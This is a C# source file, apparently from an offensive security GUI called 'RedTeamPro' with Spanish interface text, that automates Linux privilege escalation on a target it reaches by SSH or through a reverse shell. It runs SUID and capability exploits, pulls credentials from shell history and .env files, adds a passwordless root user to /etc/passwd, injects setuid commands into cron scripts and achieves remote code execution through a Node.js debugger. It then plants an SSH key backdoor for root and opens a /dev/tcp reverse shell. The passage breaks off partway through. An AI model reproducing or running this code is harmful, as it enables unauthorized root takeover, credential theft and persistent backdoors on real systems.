using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Net.Http;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using System.Threading.Tasks;
using System.Windows;
using System.Windows.Controls;
using System.Windows.Media;
using Newtonsoft.Json.Linq;

namespace RedTeamPro.Views
{
    public partial class PrivEscView : UserControl
    {
        private CancellationTokenSource? _cts;
        private int _findings;
        private static readonly HttpClient _http = new() { Timeout = TimeSpan.FromSeconds(15) };

        private bool NcMode => RbNc.IsChecked == true;
        private string SshUser => TxtPrivSshUser.Text.Trim().IfEmpty2("root");
        private string SshHost => TxtPrivSshHost.Text.Trim();
        private string SshPort => TxtPrivSshPort.Text.Trim().IfEmpty2("22");
        private string SshPass => TxtPrivSshPass.Password;
        private bool HasSsh => !string.IsNullOrEmpty(SshHost);

        public PrivEscView()
        {
            InitializeComponent();
            Loaded += (_, _) =>
            {
                var t = App.Config.Target;
                if (!string.IsNullOrEmpty(t)) TxtPrivSshHost.Text = t;
                UpdateNcStatusUI();
            };
        }

        // ── Session mode handlers ─────────────────────────────────────
        private void RbSsh_Checked(object sender, RoutedEventArgs e)
        {
            try { MainWindow.Instance.ShellOutputTap = null; } catch { }
            if (PanelSshConnect != null) PanelSshConnect.Visibility = Visibility.Visible;
            if (TxtModeSubtitle != null) TxtModeSubtitle.Text = " — via SSH sobre el target";
            UpdateNcStatusUI();
        }

        private void RbNc_Checked(object sender, RoutedEventArgs e)
        {
            try { MainWindow.Instance.ShellOutputTap = line => AppendLine(line); } catch { }
            if (PanelSshConnect != null) PanelSshConnect.Visibility = Visibility.Collapsed;
            if (TxtModeSubtitle != null) TxtModeSubtitle.Text = " — usando NC Session activa";
            UpdateNcStatusUI();
        }

        private void UpdateNcStatusUI()
        {
            if (NcDot == null || TxtNcSessionStatus == null) return;
            bool active = false;
            try { active = MainWindow.Instance.ActiveShellProcess is { HasExited: false }; }
            catch { }
            NcDot.Fill = new SolidColorBrush(active
                ? Color.FromRgb(0x00, 0xFF, 0x88)
                : Color.FromRgb(0x2A, 0x3A, 0x4A));
            TxtNcSessionStatus.Text = active ? "● sesión NC activa" : "○ sin sesión NC";
            TxtNcSessionStatus.Foreground = new SolidColorBrush(active
                ? Color.FromRgb(0x00, 0xFF, 0x88)
                : Color.FromRgb(0x3A, 0x50, 0x60));
        }

        private bool ValidateTarget()
        {
            if (NcMode)
            {
                bool active = false;
                try { active = MainWindow.Instance.ActiveShellProcess is { HasExited: false }; }
                catch { }
                if (!active)
                {
                    AppendOut("[!] No hay sesión NC activa.\n    Ve a Netcat → inicia listener y espera una reverse shell.\n");
                    SetStatus("Sin sesión NC activa");
                    return false;
                }
                UpdateNcStatusUI();
                return true;
            }
            return ValidateSsh();
        }

        // ── SSH test / NC test ─────────────────────────────────────────
        private async void BtnTestSsh_Click(object sender, RoutedEventArgs e)
        {
            if (NcMode)
            {
                if (!ValidateTarget()) return;
                Start("Probando sesión NC con id...");
                try { await RunOnTarget("id && uname -a"); Done(); }
                catch (OperationCanceledException) { SetStatus("Cancelado"); }
                return;
            }
            if (!HasSsh) { AppendOut("[!] Introduce el host SSH\n"); return; }
            _cts?.Cancel(); _cts = new CancellationTokenSource();
            SetStatus("Probando conexión SSH...");
            TxtOutput.Text = "";
            try
            {
                await RunOnTarget("id && uname -a");
                TxtSshStatus.Text = $"✓ {SshUser}@{SshHost}";
                TxtSshStatus.Foreground = new SolidColorBrush(Color.FromRgb(0x00, 0xFF, 0x88));
                SetStatus("SSH OK");
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── MODO AUTOMÁTICO ──────────────────────────────────────────────
        private System.Diagnostics.Process? _tunnelProcess;

        private async void BtnAutoPrivEsc_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            _findings = 0;
            _cts?.Cancel(); _cts = new CancellationTokenSource();
            TxtOutput.Text = "";
            SetStatus("AUTO PRIVESC — ejecutando...");

            try
            {
                AppendOut($"[AUTO PRIVESC] {SshUser}@{SshHost}\n{new string('═', 60)}\n\n");

                AppendSection("SISTEMA / USUARIO");
                await RunOnTarget("id && uname -a && hostname && cat /etc/os-release 2>/dev/null | head -3");

                AppendSection("SUDO");
                await RunOnTarget("sudo -l 2>&1");

                AppendSection("SERVICIOS INTERNOS (ss -tulnp)");
                var ports = await RunOnTargetCapture("ss -tulnp 2>/dev/null || netstat -tulnp 2>/dev/null");
                AppendOut(ports);
                var internal_ = ParseInternalPorts(ports);
                if (internal_.Count > 0)
                {
                    AppendOut($"\n[!] Puertos internos detectados ({internal_.Count}):\n");
                    foreach (var (proto, addr, port, proc) in internal_)
                    {
                        var note = GetPortNote(port);
                        AppendOut($"  {proto} {addr}:{port}  {proc}  {note}\n");
                        _findings++;
                    }
                    Dispatcher.BeginInvoke(() => PopulatePortList(internal_));
                }

                AppendSection("SUID BINARIES");
                await RunOnTarget("find / -perm -4000 -type f 2>/dev/null | head -25");

                AppendSection("CAPABILITIES");
                await RunOnTarget("getcap -r / 2>/dev/null");

                AppendSection("CRON JOBS");
                await RunOnTarget("crontab -l 2>/dev/null; cat /etc/crontab 2>/dev/null");

                AppendSection("WRITABLE PATHS");
                await RunOnTarget("find /etc /opt /srv /var/www -writable -type f 2>/dev/null | head -15");

                AppendSection("DOCKER / CONTAINER");
                await RunOnTarget("cat /proc/1/cgroup 2>/dev/null | head -3; ls /.dockerenv 2>/dev/null && echo '[!] DENTRO DE DOCKER'");

                AppendSection("CREDENCIALES RÁPIDO");
                await RunOnTarget("cat /home/*/.bash_history /root/.bash_history 2>/dev/null | grep -iE 'pass|token|secret' | head -10");
                await RunOnTarget("find / -maxdepth 4 -name '.env' -o -name '.git-credentials' 2>/dev/null | grep -v /proc | head -5");

                TxtFindings.Text = _findings > 0 ? $"⚠ {_findings} hallazgos" : "";
                AppendOut($"\n{new string('═', 60)}\n[+] AUTO PRIVESC completo — {_findings} hallazgos\n");
                SetStatus($"Completado — {_findings} hallazgos");
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnScanInternalPorts_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            _cts?.Cancel(); _cts = new CancellationTokenSource();
            Start("Detectando puertos internos con ss -tulnp...");
            try
            {
                var raw = await RunOnTargetCapture("ss -tulnp 2>/dev/null || netstat -tulnp 2>/dev/null");
                AppendOut(raw);
                var list = ParseInternalPorts(raw);
                Dispatcher.BeginInvoke(() => PopulatePortList(list));

                // Auto-tunnel: pick most interesting internal port
                var priority = new[] { "9229","2375","6379","5432","3306","27017","8080","8000","3000" };
                var best = list.FirstOrDefault(s =>
                    (s.addr.StartsWith("127.") || s.addr == "*") &&
                    priority.Contains(s.port));

                if (best != default)
                {
                    var localP = best.port == "3000" ? "8081" : best.port;
                    AppendOut($"\n[!] Puerto interesante detectado: {best.port} — creando túnel automático...\n");
                    await CreateTunnel(localP, best.port);
                }
                else
                {
                    AppendOut($"\n[+] {list.Count} servicios — selecciona uno en la lista para crear el túnel.\n");
                }
                SetStatus($"{list.Count} servicios encontrados");
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private void PopulatePortList(List<(string proto, string addr, string port, string proc)> services)
        {
            LstInternalPorts.Items.Clear();
            foreach (var (proto, addr, port, proc) in services)
            {
                var note = GetPortNote(port);
                var item = new ListBoxItem
                {
                    Content = $"{proto} :{port}  {addr}  {proc}{note}",
                    Tag     = port,
                    Foreground = addr is "127.0.0.1" or "127.0.0.53" or "127.0.0.54"
                        ? new SolidColorBrush(Color.FromRgb(0xFF, 0xBD, 0x2E))
                        : new SolidColorBrush(Color.FromRgb(0x00, 0xFF, 0x88))
                };
                LstInternalPorts.Items.Add(item);
            }
        }

        private void LstInternalPorts_SelectionChanged(object sender, SelectionChangedEventArgs e)
        {
            if (LstInternalPorts.SelectedItem is ListBoxItem { Tag: string port })
                TxtTunnelRemotePort.Text = port;
        }

        private static List<(string proto, string addr, string port, string proc)> ParseInternalPorts(string raw)
        {
            var result = new List<(string, string, string, string)>();
            foreach (var line in raw.Split('\n', StringSplitOptions.RemoveEmptyEntries))
            {
                // Skip header
                if (line.StartsWith("State") || line.StartsWith("Proto") || line.StartsWith("Netid")) continue;
                var cols = line.Split(new[]{' ', '\t'}, StringSplitOptions.RemoveEmptyEntries);
                if (cols.Length < 4) continue;

                // ss format: State Recv-Q Send-Q Local:Port Peer:Port [Process]
                // netstat format: Proto Recv-Q Send-Q Local:Port Foreign:Port State [PID/Program]
                string proto, localFull, proc;
                if (cols[0] is "LISTEN" or "ESTAB" or "UNCONN") // ss output
                {
                    proto     = cols.Length > 0 ? "tcp" : "?";
                    localFull = cols.Length >= 4 ? cols[3] : "";
                    proc      = cols.Length >= 6 ? cols[5] : "";
                }
                else // netstat
                {
                    proto     = cols[0];
                    localFull = cols.Length >= 4 ? cols[3] : "";
                    proc      = cols.Length >= 7 ? cols[6] : "";
                }

                // Extract address and port from Local
                var lastColon = localFull.LastIndexOf(':');
                if (lastColon < 0) continue;
                var addr = lastColon == 0 ? "*" : localFull[..lastColon];
                var port = localFull[(lastColon + 1)..];
                if (!int.TryParse(port, out _)) continue;

                // Strip IPv6 brackets
                addr = addr.TrimStart('[').TrimEnd(']');
                if (addr is "::1") addr = "127.0.0.1";

                result.Add((proto, addr, port, proc.Length > 30 ? proc[..30] : proc));
            }
            return result;
        }

        private static string GetPortNote(string port) => port switch
        {
            "9229" => "  ← Node.js debugger (RCE vía CDP!)",
            "8080" or "8000" or "8008" => "  ← Web app interna",
            "3000" => "  ← Web app (Grafana/Gitea/NodeJS?)",
            "5432" => "  ← PostgreSQL",
            "3306" => "  ← MySQL/MariaDB",
            "6379" => "  ← Redis",
            "27017" => "  ← MongoDB",
            "5985" or "5986" => "  ← WinRM",
            "2375" or "2376" => "  ← Docker API (RCE!)",
            "11211" => "  ← Memcached",
            "4444" or "4445" or "1234" => "  ← Posible reverse shell",
            _ => ""
        };

        private async void BtnCreateTunnel_Click(object sender, RoutedEventArgs e) =>
            await CreateTunnel(TxtTunnelLocalPort.Text.Trim(), TxtTunnelRemotePort.Text.Trim());

        private async Task CreateTunnel(string localPort, string remotePort)
        {
            if (!HasSsh) { TxtTunnelStatus.Text = "[!] Configura SSH primero."; return; }
            if (string.IsNullOrEmpty(localPort) || string.IsNullOrEmpty(remotePort))
            {
                TxtTunnelStatus.Text = "[!] Indica ambos puertos.";
                return;
            }

            _tunnelProcess?.Kill();
            _tunnelProcess = null;

            var passArg  = !string.IsNullOrEmpty(SshPass)
                ? $"sshpass -p '{SshPass.Replace("'", "'\\''")}' "
                : "";
            var sshTunnel = $"{passArg}ssh -o StrictHostKeyChecking=no -o ServerAliveInterval=30 " +
                            $"-o ExitOnForwardFailure=yes -N " +
                            $"-L {localPort}:127.0.0.1:{remotePort} -p {SshPort} {SshUser}@{SshHost}";

            AppendOut($"\n[TÚNEL] ssh -L {localPort}:127.0.0.1:{remotePort} {SshUser}@{SshHost}\n");
            AppendOut($"[+] Accede: http://127.0.0.1:{localPort}  |  nc 127.0.0.1 {localPort}\n");

            TxtTunnelStatus.Text = $"Estableciendo túnel :{localPort} → target:{remotePort}...";
            TxtTunnelLocalPort.Text  = localPort;
            TxtTunnelRemotePort.Text = remotePort;

            var cts = new CancellationTokenSource();
            (_tunnelProcess, _) = App.Tools.StartInteractive(sshTunnel, _ => { }, cts.Token);
            await Task.Delay(1800);

            if (_tunnelProcess != null && !_tunnelProcess.HasExited)
            {
                TxtTunnelStatus.Text = $"✓ Túnel activo  127.0.0.1:{localPort} → {SshHost}:{remotePort}";
                AppendOut($"[+] Túnel activo — puerto local: {localPort}\n");
                SetStatus($"Túnel :{localPort} → :{remotePort} activo");
            }
            else
            {
                TxtTunnelStatus.Text = "[!] Falló — comprueba credenciales/puerto.";
                AppendOut("[!] El túnel SSH no se pudo establecer.\n");
            }
        }

        private void BtnCloseTunnel_Click(object sender, RoutedEventArgs e)
        {
            try { _tunnelProcess?.Kill(); } catch { }
            _tunnelProcess = null;
            TxtTunnelStatus.Text = "Túnel cerrado.";
            SetStatus("Túnel cerrado");
        }

        // ── HACERME ROOT (auto-exploit) ───────────────────────────────
        private async void BtnHacermeRoot_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            _findings = 0;
            _cts?.Cancel(); _cts = new CancellationTokenSource();
            TxtOutput.Text = "";
            SetStatus("ROOT HUNTER — buscando vectores...");

            AppendOut($"[ROOT HUNTER] {SshUser}@{SshHost}\n{new string('═', 60)}\n\n");
            try
            {
                // Current user
                var whoami = await RunOnTargetCapture("id 2>&1");
                AppendOut($"[*] Usuario actual: {whoami.Trim()}\n\n");
                if (whoami.Contains("uid=0"))
                {
                    AppendOut("[+] ¡Ya eres root! No hace falta escalar.\n");
                    SetStatus("¡Ya eres root!");
                    return;
                }

                // 1 — sudo NOPASSWD
                AppendOut("[1/6] Comprobando sudo -l...\n");
                var sudoL = await RunOnTargetCapture("sudo -l 2>&1");
                if (sudoL.Contains("NOPASSWD"))
                {
                    AppendOut($"[!!!] HALLAZGO: sudo NOPASSWD disponible!\n{sudoL.Trim()}\n");
                    AppendOut("[*] Intentando sudo bash / sudo su...\n");
                    await RunOnTarget("sudo bash -c 'id && whoami' 2>/dev/null || sudo su -c 'id' 2>/dev/null");
                    AppendOut("[+] Ejecuta manualmente: sudo bash   o   sudo su\n\n");
                    _findings++;
                }
                else
                    AppendOut("  sin NOPASSWD\n\n");

                // 2 — SUID GTFOBins
                AppendOut("[2/6] Buscando SUID GTFOBins...\n");
                var suid = await RunOnTargetCapture("find / -perm -4000 -type f 2>/dev/null");
                var gtfo = new Dictionary<string, string>
                {
                    { "find",    "find . -exec /bin/sh -p \\;" },
                    { "bash",    "bash -p -c id" },
                    { "dash",    "dash -p -c id" },
                    { "env",     "env /bin/sh -p -c id" },
                    { "python3", "python3 -c 'import os;os.setuid(0);os.system(\"id\")'" },
                    { "python",  "python -c 'import os;os.setuid(0);os.system(\"id\")'" },
                    { "perl",    "perl -e 'use POSIX;setuid(0);system(\"id\")'" },
                    { "ruby",    "ruby -e 'Process::Sys.setuid(0);exec(\"id\")'" },
                    { "node",    "node -e 'process.setuid(0);require(\"child_process\").execSync(\"id\",{stdio:\"inherit\"})'" },
                    { "awk",     "awk 'BEGIN{system(\"/bin/sh -p -c id\")}'" },
                    { "vim",     "vim -c ':py3 import os;os.setuid(0);os.system(\"id\")' -c ':q!'" },
                    { "nmap",    "nmap --interactive" },
                    { "pkexec",  "# CVE-2021-4034 — pkexec vulnerable!" },
                };
                bool foundSuid = false;
                foreach (var (bin, cmd) in gtfo)
                {
                    if (Regex.IsMatch(suid, $@"/{bin}(\s|$)"))
                    {
                        AppendOut($"[!!!] HALLAZGO: SUID {bin} encontrado!\n");
                        AppendOut($"  Exploit: {cmd}\n");
                        if (!cmd.StartsWith("#"))
                        {
                            AppendOut("  Ejecutando...\n");
                            await RunOnTarget($"{cmd} 2>&1 | head -3");
                        }
                        _findings++;
                        foundSuid = true;
                        break;
                    }
                }
                if (!foundSuid) AppendOut("  sin binarios SUID triviales\n");
                AppendOut("\n");

                // 3 — Capabilities
                AppendOut("[3/6] Buscando capabilities peligrosas...\n");
                var caps = await RunOnTargetCapture("getcap -r / 2>/dev/null");
                if (caps.Contains("cap_setuid") || caps.Contains("cap_sys_admin") || caps.Contains("cap_net_raw"))
                {
                    AppendOut($"[!!!] HALLAZGO: Capabilities explotables!\n{caps.Trim()}\n");
                    var pyMatch = Regex.Match(caps, @"(/\S*python[^\s]*)\s.*cap_setuid");
                    if (pyMatch.Success)
                    {
                        var py = pyMatch.Groups[1].Value;
                        AppendOut($"  Exploit: {py} -c 'import os;os.setuid(0);os.system(\"id\")'\n");
                        await RunOnTarget($"{py} -c 'import os;os.setuid(0);os.system(\"id\")' 2>&1");
                    }
                    _findings++;
                }
                else AppendOut("  sin capabilities peligrosas\n");
                AppendOut("\n");

                // 4 — Writable /etc/passwd
                AppendOut("[4/6] Verificando /etc/passwd escribible...\n");
                var passwdW = await RunOnTargetCapture("test -w /etc/passwd && echo WRITABLE");
                if (passwdW.Contains("WRITABLE"))
                {
                    AppendOut("[!!!] HALLAZGO: /etc/passwd es escribible!\n");
                    AppendOut("  Añadiendo usuario backdoor sin contraseña (uid=0)...\n");
                    await RunOnTarget("echo 'hacked::0:0:hacked:/root:/bin/bash' >> /etc/passwd");
                    await RunOnTarget("su hacked -c 'id' 2>/dev/null || echo 'ejecuta: su hacked'");
                    _findings++;
                }
                else AppendOut("  /etc/passwd no escribible\n\n");

                // 5 — Docker socket
                AppendOut("[5/6] Docker socket...\n");
                var dockCheck = await RunOnTargetCapture("ls /var/run/docker.sock 2>/dev/null && echo DOCKER");
                if (dockCheck.Contains("DOCKER"))
                {
                    AppendOut("[!!!] HALLAZGO: Docker socket accesible!\n");
                    AppendOut("  Exploit: docker run --rm -v /:/mnt alpine chroot /mnt sh\n");
                    await RunOnTarget("docker run --rm -v /:/mnt alpine chroot /mnt id 2>&1 | head -3");
                    _findings++;
                }
                else AppendOut("  sin socket Docker accesible\n\n");

                // 5b — Node.js CDP on port 9229 (running as root)
                AppendOut("[5b] Verificando Node.js debugger en puerto 9229...\n");
                var nodeCheck = await RunOnTargetCapture("ss -tlnp 2>/dev/null | grep 9229");
                if (nodeCheck.Contains("9229"))
                {
                    AppendOut("[!!!] HALLAZGO: Node.js debugger (port 9229) — corriendo como root!\n");
                    _findings++;

                    var localPort = TxtCdpPort.Text.Trim().IfEmpty2("8888");

                    // If tunnel not already active, create it automatically
                    bool cdpReachable = false;
                    try
                    {
                        using var probe = new HttpClient { Timeout = TimeSpan.FromSeconds(3) };
                        await probe.GetStringAsync($"http://127.0.0.1:{localPort}/json");
                        cdpReachable = true;
                        AppendOut($"  ✓ Túnel CDP ya activo en :{localPort}\n");
                    }
                    catch
                    {
                        AppendOut($"  → Túnel no activo. Creando ssh -L {localPort}:127.0.0.1:9229 {SshUser}@{SshHost}...\n");
                        await CreateTunnel(localPort, "9229");
                        await Task.Delay(2500);
                        try
                        {
                            using var probe2 = new HttpClient { Timeout = TimeSpan.FromSeconds(5) };
                            await probe2.GetStringAsync($"http://127.0.0.1:{localPort}/json");
                            cdpReachable = true;
                            AppendOut($"  ✓ Túnel establecido en :{localPort}\n");
                        }
                        catch (Exception ex)
                        {
                            AppendOut($"  [!] Túnel fallido: {ex.Message}\n");
                            AppendOut($"  → Crea el túnel manualmente y pulsa ROOT de nuevo:\n");
                            AppendOut($"    ssh -L {localPort}:127.0.0.1:9229 {SshUser}@{SshHost}\n");
                        }
                    }

                    if (cdpReachable)
                    {
                        try
                        {
                            var jsonResp = await _http.GetStringAsync($"http://127.0.0.1:{localPort}/json");
                            var arr  = JArray.Parse(jsonResp);
                            var wsUrl = arr.First?["webSocketDebuggerUrl"]?.ToString();
                            if (!string.IsNullOrEmpty(wsUrl))
                            {
                                AppendOut($"[!!!] CDP listo — ejecutando id como root...\n");
                                var cdpOut = await RunCdpCommand(wsUrl, "id");
                                AppendOut($"  {cdpOut.Trim()}\n");
                                if (cdpOut.Contains("uid=0"))
                                    await ObtenerShellRoot(wsUrl);
                                else
                                    AppendOut($"  [~] Proceso Node no corre como root. cdpOut={cdpOut.Trim()}\n");
                            }
                            else AppendOut("  [!] No se obtuvo webSocketDebuggerUrl de /json\n");
                        }
                        catch (Exception ex) { AppendOut($"  [!] Error CDP: {ex.Message}\n"); }
                    }
                }
                else AppendOut("  puerto 9229 no detectado\n\n");

                // 6 — Cron writable scripts
                AppendOut("[6/6] Buscando scripts de cron escribibles...\n");
                var cronFiles = await RunOnTargetCapture("cat /etc/crontab 2>/dev/null; ls /etc/cron.d/ 2>/dev/null");
                var scriptMatch = Regex.Matches(cronFiles, @"(/\S+\.sh)");
                foreach (Match m in scriptMatch)
                {
                    var script = m.Value;
                    var wCheck = await RunOnTargetCapture($"test -w '{script}' && echo WRITABLE");
                    if (wCheck.Contains("WRITABLE"))
                    {
                        AppendOut($"[!!!] HALLAZGO: Script cron escribible: {script}\n");
                        AppendOut($"  Inyectando chmod +s en /bin/bash...\n");
                        await RunOnTarget($"echo 'chmod u+s /bin/bash' >> '{script}'");
                        AppendOut("  Espera al siguiente cron y ejecuta: bash -p\n");
                        _findings++;
                        break;
                    }
                }
                if (_findings == 0) AppendOut("  sin scripts cron escribibles\n");

                // Summary
                AppendOut($"\n{new string('═', 60)}\n");
                if (_findings > 0)
                {
                    AppendOut($"[!!!] {_findings} VECTOR(ES) DE ESCALADA ENCONTRADO(S)\n");
                    AppendOut("[*] Revisa las líneas marcadas con [!!!] arriba\n");
                    TxtFindings.Text = $"⚠ {_findings} vectores ROOT";
                }
                else
                {
                    AppendOut("[~] No se encontraron vectores triviales.\n");
                    AppendOut("[*] Prueba: LinPEAS, Full PrivEsc Check, o Node.js CDP si hay túnel activo.\n");
                    TxtFindings.Text = "";
                }
                SetStatus($"ROOT HUNTER — {_findings} vector(es) encontrado(s)");
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── NODE.JS CDP EXPLOIT ───────────────────────────────────────
        private async void BtnCdpEnum_Click(object sender, RoutedEventArgs e)
        {
            var port = TxtCdpPort.Text.Trim().IfEmpty2("8888");
            Start($"Enumerando targets CDP en 127.0.0.1:{port}...");
            try
            {
                var json = await _http.GetStringAsync($"http://127.0.0.1:{port}/json");
                AppendOut($"[CDP] Targets en :{port}/json\n\n{json}\n");

                var arr = JArray.Parse(json);
                foreach (var t in arr)
                {
                    AppendOut($"  [{t["type"]}] {t["title"]}\n");
                    AppendOut($"  URL: {t["url"]}\n");
                    AppendOut($"  WS:  {t["webSocketDebuggerUrl"]}\n\n");
                }
                SetStatus($"CDP: {arr.Count} target(s) encontrado(s)");
            }
            catch (HttpRequestException ex)
            {
                AppendOut($"[!] Error HTTP: {ex.Message}\n");
                AppendOut($"    ¿Está el túnel activo? ssh -L {port}:127.0.0.1:9229 user@target\n");
                SetStatus("Error CDP — comprueba el túnel");
            }
            catch (Exception ex) { AppendOut($"[!] {ex.Message}\n"); SetStatus("Error"); }
        }

        private async void BtnCdpRce_Click(object sender, RoutedEventArgs e)
        {
            var port = TxtCdpPort.Text.Trim().IfEmpty2("8888");
            var cmd  = TxtCdpCmd.Text.Trim();
            if (string.IsNullOrEmpty(cmd)) { AppendOut("[!] Introduce un comando.\n"); return; }

            Start($"CDP RCE → ejecutando: {cmd}");
            try
            {
                // Get WS URL from /json
                var json = await _http.GetStringAsync($"http://127.0.0.1:{port}/json");
                var arr  = JArray.Parse(json);
                var wsUrl = arr.First?["webSocketDebuggerUrl"]?.ToString();
                if (string.IsNullOrEmpty(wsUrl))
                {
                    AppendOut("[!] No se encontró webSocketDebuggerUrl. Usa 'Listar targets' primero.\n");
                    SetStatus("Sin WS URL");
                    return;
                }

                AppendOut($"[CDP] WS: {wsUrl}\n");
                AppendOut($"[CDP] Comando: {cmd}\n\n");

                // Write Python3 CDP script to WSL /tmp
                var pyScript = BuildCdpScript(wsUrl, cmd);
                var tmpPath  = $"/tmp/cdp_rce_{DateTime.Now.Ticks}.py";
                await App.Wsl.RunAsync($"cat > {tmpPath} << 'PYEOF'\n{pyScript}\nPYEOF");
                await App.Tools.RunAsync($"python3 {tmpPath} 2>&1", AppendLine, _cts!.Token);
                await App.Wsl.RunAsync($"rm -f {tmpPath}");
                SetStatus("CDP RCE completado");
            }
            catch (HttpRequestException ex)
            {
                AppendOut($"[!] Error HTTP: {ex.Message}\n[!] Verifica que el túnel está activo.\n");
                SetStatus("Error CDP");
            }
            catch (Exception ex) { AppendOut($"[!] {ex.Message}\n"); SetStatus("Error"); }
        }

        private async void BtnCdpRevShell_Click(object sender, RoutedEventArgs e)
        {
            var port = TxtCdpPort.Text.Trim().IfEmpty2("8888");
            Start($"CDP → inyectando reverse shell en el target...");
            try
            {
                var json = await _http.GetStringAsync($"http://127.0.0.1:{port}/json");
                var arr  = JArray.Parse(json);
                var wsUrl = arr.First?["webSocketDebuggerUrl"]?.ToString();
                if (string.IsNullOrEmpty(wsUrl))
                {
                    AppendOut("[!] Sin webSocketDebuggerUrl. Usa 'Listar targets' primero.\n");
                    return;
                }

                // Write reverse shell via process.mainModule.require (bare require fails in inspector)
                var rsCmd = $"bash -c 'bash -i >& /dev/tcp/{SshHost}/4444 0>&1'";
                var jsPayload = $"process.mainModule.require('fs').writeFileSync('/tmp/rs.sh','#!/bin/bash\\n{rsCmd}\\n');process.mainModule.require('child_process').execSync('chmod +x /tmp/rs.sh');";
                AppendOut($"[CDP] Escribiendo /tmp/rs.sh en el target...\n");
                var pyScript = BuildCdpScript(wsUrl, jsPayload, isJs: true);
                var tmpPath  = $"/tmp/cdp_rs_{DateTime.Now.Ticks}.py";
                await App.Wsl.RunAsync($"cat > {tmpPath} << 'PYEOF'\n{pyScript}\nPYEOF");
                await App.Tools.RunAsync($"python3 {tmpPath} 2>&1", AppendLine, _cts!.Token);
                await App.Wsl.RunAsync($"rm -f {tmpPath}");
                AppendOut($"\n[+] /tmp/rs.sh escrito en el target.\n");
                AppendOut($"[*] Abre listener: nc -lvnp 4444\n");
                AppendOut($"[*] Ejecuta en target: bash /tmp/rs.sh\n");
                AppendOut($"    o via CDP: comando = 'bash /tmp/rs.sh'\n");
                SetStatus("Reverse shell inyectado en /tmp/rs.sh");
            }
            catch (Exception ex) { AppendOut($"[!] {ex.Message}\n"); SetStatus("Error"); }
        }

        // Full root shell acquisition via CDP — called automatically when root is confirmed
        private async Task ObtenerShellRoot(string wsUrl)
        {
            AppendOut("\n" + new string('▓', 55) + "\n");
            AppendOut("  ¡¡¡ ROOT OBTENIDO — INSTALANDO BACKDOOR SSH !!!\n");
            AppendOut(new string('▓', 55) + "\n\n");

            // Step 1: copy SSH authorized_keys to root
            var copyCmd = $"mkdir -p /root/.ssh && " +
                          $"(cat /home/{SshUser}/.ssh/authorized_keys >> /root/.ssh/authorized_keys 2>/dev/null; " +
                          $"cat /home/{SshUser}/.ssh/id_rsa.pub >> /root/.ssh/authorized_keys 2>/dev/null); " +
                          $"sort -u /root/.ssh/authorized_keys -o /root/.ssh/authorized_keys 2>/dev/null; " +
                          $"chmod 700 /root/.ssh; chmod 600 /root/.ssh/authorized_keys; echo SSH_OK";
            AppendOut("[1/3] Copiando clave SSH a /root/.ssh/...\n");
            var cpOut = await RunCdpCommand(wsUrl, copyCmd);
            var sshOk = cpOut.Contains("SSH_OK");
            AppendOut(sshOk ? "  ✓ Clave instalada\n" : $"  [~] {cpOut.Trim()}\n");

            // Step 2: try SSH as root
            if (sshOk)
            {
                AppendOut("[2/3] Probando SSH como root...\n");
                var rootCheck = await App.Wsl.RunAsync(
                    $"ssh -o StrictHostKeyChecking=no -o BatchMode=yes -o ConnectTimeout=5 -p {SshPort} root@{SshHost} 'id && hostname && cat /root/root.txt 2>/dev/null' 2>&1");

                if (rootCheck.Contains("uid=0"))
                {
                    AppendOut($"\n{new string('═', 55)}\n");
                    AppendOut("  SSH ROOT CONFIRMADO\n");
                    AppendOut($"{new string('═', 55)}\n");
                    AppendOut(rootCheck.Trim() + "\n");
                    AppendOut(new string('═', 55) + "\n\n");

                    Dispatcher.BeginInvoke(() =>
                    {
                        TxtPrivSshUser.Text     = "root";
                        TxtSshStatus.Text       = $"✓ root@{SshHost}";
                        TxtSshStatus.Foreground = new SolidColorBrush(Color.FromRgb(0xFF, 0x33, 0x55));
                        TxtFindings.Text        = "✓ ROOT OBTENIDO";
                    });

                    AppendOut("[*] Abriendo consola interactiva root → pestaña Netcat...\n");
                    var passArg = !string.IsNullOrEmpty(SshPass)
                        ? $"sshpass -p '{SshPass.Replace("'", "'\\''")}' "
                        : "";
                    var rootSshCmd = $"{passArg}ssh -tt -i /tmp/root_key -o StrictHostKeyChecking=no -o BatchMode=yes -p {SshPort} root@{SshHost}";
                    var ncRoot = MainWindow.Instance.NetcatPanel;
                    MainWindow.Instance.NavigateTo("Netcat");
                    _ = Task.Run(async () =>
                    {
                        await Task.Delay(400);
                        await ncRoot.Dispatcher.BeginInvoke(async () =>
                            await ncRoot.StartSshSession(rootSshCmd, "SSH ROOT"));
                    });
                    SetStatus("¡ROOT! Consola abierta en pestaña Netcat");
                    return;
                }
                AppendOut($"  SSH root: {rootCheck.Trim()}\n");
                AppendOut("  [~] PermitRootLogin puede estar desactivado. Intentando reverse shell...\n");
            }

            // Step 3: fallback — reverse shell via CDP
            AppendOut("[3/3] Fallback: reverse shell como root...\n");
            var attackerIp = (await App.Wsl.RunAsync(
                "ip addr show tun0 2>/dev/null | grep 'inet ' | awk '{print $2}' | cut -d/ -f1")).Trim();
            if (string.IsNullOrEmpty(attackerIp))
                attackerIp = (await App.Wsl.RunAsync(
                    "ip addr show eth0 2>/dev/null | grep 'inet ' | awk '{print $2}' | cut -d/ -f1")).Trim();

            if (string.IsNullOrEmpty(attackerIp))
            {
                AppendOut("[!] No se detectó IP VPN (tun0). Usa el panel CDP → 'Terminal ROOT' manualmente.\n");
                AppendOut($"    Comando CDP: bash -c 'bash -i >& /dev/tcp/TU_IP/4444 0>&1'\n");
                SetStatus("CDP root OK — reverse shell manual");
                return;
            }

            const int lport = 4444;
            AppendOut($"  IP atacante: {attackerIp} — abriendo listener en Netcat tab (:{lport})...\n");

            // Open nc listener in Netcat tab → has interactive input + auto TTY upgrade
            var nc = MainWindow.Instance.NetcatPanel;
            MainWindow.Instance.NavigateTo("Netcat");
            _ = Task.Run(async () =>
            {
                await Task.Delay(300);
                await nc.Dispatcher.BeginInvoke(async () => await nc.StartNcListener(lport));
            });
            await Task.Delay(900);

            // Fire reverse shell via CDP
            AppendOut("[*] Disparando reverse shell como root vía CDP...\n");
